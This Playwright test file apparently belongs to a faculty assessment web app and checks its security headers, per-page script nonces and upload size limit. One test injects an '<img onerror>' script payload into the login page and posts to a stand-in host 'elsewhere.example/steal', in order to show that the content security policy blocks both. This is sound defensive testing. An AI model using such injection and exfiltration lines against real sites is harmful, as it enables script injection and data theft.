import { expect } from "@playwright/test";
import { answerSheet, approvedAssessment, policyBreaches, signInFaculty, test } from "./support";

test("pages cannot be framed and the unused image optimizer is off", async ({ request }) => {
  const page = await request.get("/faculty/workflow");
  expect(page.headers()["content-security-policy"]).toContain("frame-ancestors 'none'");
  expect(page.headers()["x-content-type-options"]).toBe("nosniff");
  expect(page.headers()["x-powered-by"]).toBeUndefined();
  for (const url of ["/next.svg", "/favicon.ico"]) {
    const image = await request.get(`/_next/image?url=${encodeURIComponent(url)}&w=640&q=75`);
    expect(image.status(), url).toBe(404);
  }
});

test("a script that somebody injects does not run, and nothing is sent to another site", async ({ page, request }) => {
  const nonces = [];
  for (const url of ["/", "/faculty/login", "/faculty/login", "/no-such-page"]) {
    const res = await request.get(url);
    const policy = res.headers()["content-security-policy"];
    const nonce = /script-src 'self' 'nonce-([^']+)'(;|$)/.exec(policy)?.[1];
    expect(nonce, `${url}: ${policy}`).toBeTruthy();
    nonces.push(nonce);
    const scripts = (await res.text()).match(/<script\b[^>]*>/g) ?? [];
    expect(scripts.length, url).toBeGreaterThan(0);
    for (const script of scripts) expect(script, url).toContain(`nonce="${nonce}"`);
  }
  expect(new Set(nonces).size, "a new number for every page").toBe(nonces.length);

  await page.goto("/faculty/login");
  const ran = await page.evaluate(async () => {
    const w = window as unknown as { injected: string[] };
    w.injected = [];
    const box = document.createElement("div");
    box.innerHTML = `<img src="/no-such.png" onerror="window.injected.push('handler')">`;
    document.body.append(box);
    const inline = document.createElement("script");
    inline.textContent = "window.injected.push('inline')";
    document.body.append(inline);
    const sent = await fetch("https://elsewhere.example/steal", { method: "POST", mode: "no-cors", body: "x" }).then(() => true, () => false);
    await new Promise((done) => setTimeout(done, 500));
    return { injected: w.injected, sent };
  });
  expect(ran).toEqual({ injected: [], sent: false });
  // This test breaks the rules on purpose. Every other test fails if a page breaks them (support.ts).
  expect(policyBreaches(page).length).toBeGreaterThanOrEqual(3);
  policyBreaches(page).length = 0;
});

test("an answer sheet over the size limit is refused with the reason", async ({ page, request }) => {
  await signInFaculty(page);
  const { id } = await approvedAssessment(request);
  await page.goto(`/faculty/workflow/${id}`);
  await page.getByLabel("Student roll number").fill("R-BIG");
  const sheet = answerSheet([]);
  const buffer = Buffer.concat([sheet.buffer, Buffer.alloc(16 * 1024 * 1024)]);
  await page.getByLabel("Choose answer sheet").setInputFiles({ ...sheet, buffer });
  await expect(page.getByText("File exceeds the upload size limit.")).toBeVisible();
});
